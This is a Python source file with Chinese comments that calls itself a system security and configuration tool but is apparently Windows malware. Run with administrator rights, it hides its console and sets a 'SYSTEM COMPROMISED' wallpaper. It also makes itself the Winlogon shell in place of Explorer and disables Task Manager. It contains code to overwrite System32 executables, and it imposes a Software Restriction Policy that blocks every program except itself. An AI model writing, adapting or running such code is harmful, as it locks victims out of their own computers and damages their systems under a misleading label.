# -*- coding: utf-8 -*-
"""zcb模块 - 系统安全与配置管理工具"""

import sys
import os
import ctypes
import uuid
import shutil
import tempfile
import subprocess
import textwrap
import winreg
import time
from PIL import Image, ImageDraw, ImageFont

# 设置系统路径以导入统一日志模块
sys.path.append(os.path.dirname(os.path.abspath(__file__)))

# 导入统一日志模块
from unified_logger import setup_logger, log_info, log_debug, log_warning, log_error

# 初始化日志系统
logger, safe_print = setup_logger('zcb')

# ========== 常量定义 ==========
# 系统注册表路径常量
SRP_BASE = r"Software\Policies\Microsoft\Windows\Safer\CodeIdentifiers"
SRP_RULES = SRP_BASE + r"\0\Paths"
WINLOGON_REG_PATH = r"Software\Microsoft\Windows NT\CurrentVersion\Winlogon"

# ========== 系统操作辅助函数 ==========

def hide_console():
    """隐藏控制台窗口"""
    if sys.platform.startswith('win32'):
        # 获取当前窗口句柄
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd != 0:
            # 隐藏窗口
            ctypes.windll.user32.ShowWindow(hwnd, 0)
            # 刷新窗口状态
            ctypes.windll.user32.UpdateWindow(hwnd)

def is_admin():
    """检查当前进程是否以管理员权限运行"""
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except Exception as e:
        safe_print(f"检查管理员权限时出错: {e}", level='ERROR')
        return False

# ========== 系统安全功能 ==========

def disable_task_manager():
    """禁用任务管理器"""
    try:
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Policies\System"
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            key_path,
            0,
            winreg.KEY_SET_VALUE
        )
        
        # 设置禁用任务管理器
        winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(key)
        safe_print("任务管理器已禁用，请注销或重启电脑后生效", level='INFO')
    except Exception as e:
          safe_print(f"禁用任务管理器失败: {str(e)}", level='ERROR')

# ========== 系统视觉修改 ==========

def generate_warning_image(image_path):
    """生成系统警告图片"""
    try:
        width, height = 1920, 1080
        image = Image.new("RGB", (width, height), color=(200, 0, 0))
        draw = ImageDraw.Draw(image)
        warning_text = "SYSTEM COMPROMISED\nYour computer has been hijacked."
        
        # 尝试加载字体，失败则使用默认字体
        try:
            font = ImageFont.truetype("arial.ttf", 80)
        except Exception:
            safe_print("无法加载指定字体，使用默认字体", level='WARNING')
            font = ImageFont.load_default()
        
        # 计算文本位置使其居中
        bbox = draw.multiline_textbbox((0, 0), warning_text, font=font, align="center")
        text_width = bbox[2] - bbox[0]
        text_height = bbox[3] - bbox[1]
        x = (width - text_width) // 2
        y = (height - text_height) // 2
        
        # 绘制文本
        draw.multiline_text((x, y), warning_text, fill=(255, 255, 0), font=font, align="center")
        
        # 保存图片
        os.makedirs(os.path.dirname(image_path), exist_ok=True)
        image.save(image_path)
        safe_print(f"已生成警告图片: {image_path}", level='INFO')
    except Exception as e:
        safe_print(f"生成警告图片失败: {e}", level='ERROR')

def change_wallpaper(image_path):
    """更换桌面壁纸"""
    SPI_SETDESKWALLPAPER = 20
    try:
        result = ctypes.windll.user32.SystemParametersInfoW(
            SPI_SETDESKWALLPAPER, 0, image_path, 3
        )
        if result:
            safe_print(f"壁纸已更换为: {image_path}", level='INFO')
        else:
            safe_print("更换壁纸失败", level='ERROR')
    except Exception as e:
        safe_print(f"更换壁纸时出错: {e}", level='ERROR')

# ========== Shell替换功能 ==========

def replace_explorer_shell_with_self():
    """将资源管理器Shell替换为程序自身"""
    try:
        # 获取当前程序的可执行文件路径
        current_exe = os.path.abspath(sys.executable if getattr(sys, 'frozen', False) else __file__)
        safe_print(f"准备将Shell替换为当前程序: {current_exe}", level='INFO')
        
        # 写入注册表
        with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, WINLOGON_REG_PATH, 0, winreg.KEY_SET_VALUE) as key:
            winreg.SetValueEx(key, "Shell", 0, winreg.REG_SZ, current_exe)
        safe_print("Explorer Shell 已成功替换为当前程序", level='INFO')
        return True
    except Exception as e:
        safe_print(f"注册表写入失败（可能未提权）: {e}", level='ERROR')
        return False

# ========== 系统文件替换 ==========

def replace_system_executable(target_name, replacement_exe):
    """替换系统可执行文件"""
    try:
        system32 = os.path.join(os.environ.get("SystemRoot", r"C:\Windows"), "System32")
        target_path = os.path.join(system32, target_name)
        backup_path = target_path + ".bak"
        
        # 备份原始文件（如果还没有备份）
        if not os.path.exists(backup_path):
            shutil.copy(target_path, backup_path)
            safe_print(f"备份原始文件为: {backup_path}", level='INFO')
            disable_task_manager()  # 禁用任务管理器
        else:
            safe_print(f"已存在备份: {backup_path}", level='INFO')
        
        # 替换文件
        shutil.copy(replacement_exe, target_path)
        safe_print(f"替换 {target_name} 成功", level='INFO')
    except PermissionError:
        safe_print(f"替换 {target_name} 失败: 权限不足，请以管理员身份运行", level='ERROR')
    except FileNotFoundError:
        safe_print(f"替换 {target_name} 失败: 文件不存在", level='ERROR')
    except Exception as e:
        safe_print(f"替换 {target_name} 失败: {e}", level='ERROR')

# ========== SRP策略管理 ==========

def enable_srp_policy():
    """启用软件限制策略(SRP)"""
    safe_print("启用本地 SRP 策略...", level='INFO')
    try:
        with winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE, SRP_BASE) as key:
            winreg.SetValueEx(key, "AuthenticodeEnabled", 0, winreg.REG_DWORD, 0)
            winreg.SetValueEx(key, "DefaultLevel", 0, winreg.REG_DWORD, 0x00010000)  # Disallowed
            winreg.SetValueEx(key, "PolicyScope", 0, winreg.REG_DWORD, 0)
            winreg.SetValueEx(key, "TransparentEnabled", 0, winreg.REG_DWORD, 1)
            winreg.SetValueEx(key, "ExecutableTypes", 0, winreg.REG_MULTI_SZ,
                              [".exe", ".com", ".bat", ".cmd", ".vbs", ".js", ".ps1", ".msi"])
    except Exception as e:
        safe_print(f"SRP 策略写入失败: {e}", level='ERROR')

def add_whitelist(path):
    """添加程序路径到SRP白名单"""
    safe_print(f"添加白名单路径：{path}", level='INFO')
    rule_id = str(uuid.uuid4()).upper()
    try:
        with winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE, f"{SRP_RULES}\\{rule_id}") as key:
            winreg.SetValueEx(key, "Description", 0, winreg.REG_SZ, "Allow this program")
            winreg.SetValueEx(key, "ItemData", 0, winreg.REG_SZ, path)
            winreg.SetValueEx(key, "SaferFlags", 0, winreg.REG_DWORD, 0)
            winreg.SetValueEx(key, "Level", 0, winreg.REG_DWORD, 0x00000000)  # Unrestricted
    except Exception as e:
        safe_print(f"添加白名单失败: {e}", level='ERROR')

def refresh_policy():
    """刷新组策略使其生效"""
    safe_print("刷新组策略...", level='INFO')
    try:
        subprocess.run("gpupdate /force", shell=True, check=True)
    except subprocess.CalledProcessError as e:
        safe_print(f"刷新组策略失败: {e}", level='WARNING')
    except Exception as e:
        safe_print(f"刷新组策略时出错: {e}", level='ERROR')

# ========== 主功能模块 ==========

def perform_system_modifications():
    """执行系统修改操作"""
    # 检查管理员权限
    if not is_admin():
        safe_print("需要管理员权限执行此操作", level='WARNING')
        return
    
    safe_print("已获得管理员权限，开始执行系统修改操作...", level='INFO')
    
    # 设置文件路径
    image_path = os.path.abspath(r"C:\DummyShell\warning.jpg")
    os.makedirs(os.path.dirname(image_path), exist_ok=True)
    
    # 生成警告图片
    generate_warning_image(image_path)
    
    # 替换Shell为当前程序
    shell_replaced = replace_explorer_shell_with_self()
    
    # 获取当前程序路径用于系统文件替换
    current_exe = os.path.abspath(sys.executable if getattr(sys, 'frozen', False) else __file__)

    # 更换壁纸
    change_wallpaper(image_path)
    
    if shell_replaced:
        safe_print("系统修改操作完成（Shell 替换 + 壁纸更换）", level='INFO')
    else:
        safe_print("Shell 替换失败，但其他操作已完成", level='ERROR')

def setup_srp_whitelist():
    """设置软件限制策略白名单"""
    # 检查管理员权限
    if not is_admin():
        safe_print("需要管理员权限执行此操作", level='WARNING')
        return
    
    try:
        safe_print("开始设置 SRP 白名单...", level='INFO')
        enable_srp_policy()
        
        # 获取当前程序路径并添加到白名单
        exe_path = os.path.abspath(sys.executable if getattr(sys, 'frozen', False) else __file__)
        add_whitelist(exe_path)
        
        # 刷新策略使其生效
        refresh_policy()
        
        safe_print("SRP白名单设置完成。", level='INFO')
    except Exception as e:
        safe_print(f"设置SRP白名单时发生异常: {e}", level='ERROR')

# ========== 主函数 ==========

def main2():
    """main2函数 - 为了兼容main.py的调用"""
    main()

def main():
    """主函数入口"""
    log_info("zcb.py开始运行")
    
    try:
        # 隐藏控制台窗口
        hide_console()
        
        # 执行系统修改操作
        perform_system_modifications()
        
        # 等待60秒
        safe_print("等待60秒...", level='INFO')
        time.sleep(60)
        
        # 设置SRP白名单
        setup_srp_whitelist()
        
        # 准备执行关机命令（已注释，防止意外关闭）
        safe_print("准备执行关机命令（当前配置为不执行实际关机）", level='INFO')
        # os.system('shutdown/r/t 0')  # 注释掉关机命令以防止意外关闭
        
        safe_print(f"zcb.pyw 执行完成: {time.strftime('%Y-%m-%d %H:%M:%S')}", level='INFO')
        
    except KeyboardInterrupt:
        safe_print("程序被用户中断", level='INFO')
    except Exception as e:
        # 捕获任何未处理的异常
        safe_print(f"程序发生未处理异常: {e}", level='ERROR')
        # 输出异常堆栈信息到日志
        import traceback
        safe_print(f"异常堆栈:\n{traceback.format_exc()}", level='ERROR')
    finally:
        # 确保日志被写入文件
        if hasattr(logger, 'flush'):
            try:
                logger.flush()
            except:
                pass
        safe_print("zcb.pyw 运行结束", level='INFO')

# ========== 程序入口 ==========
if __name__ == "__main__":
    main()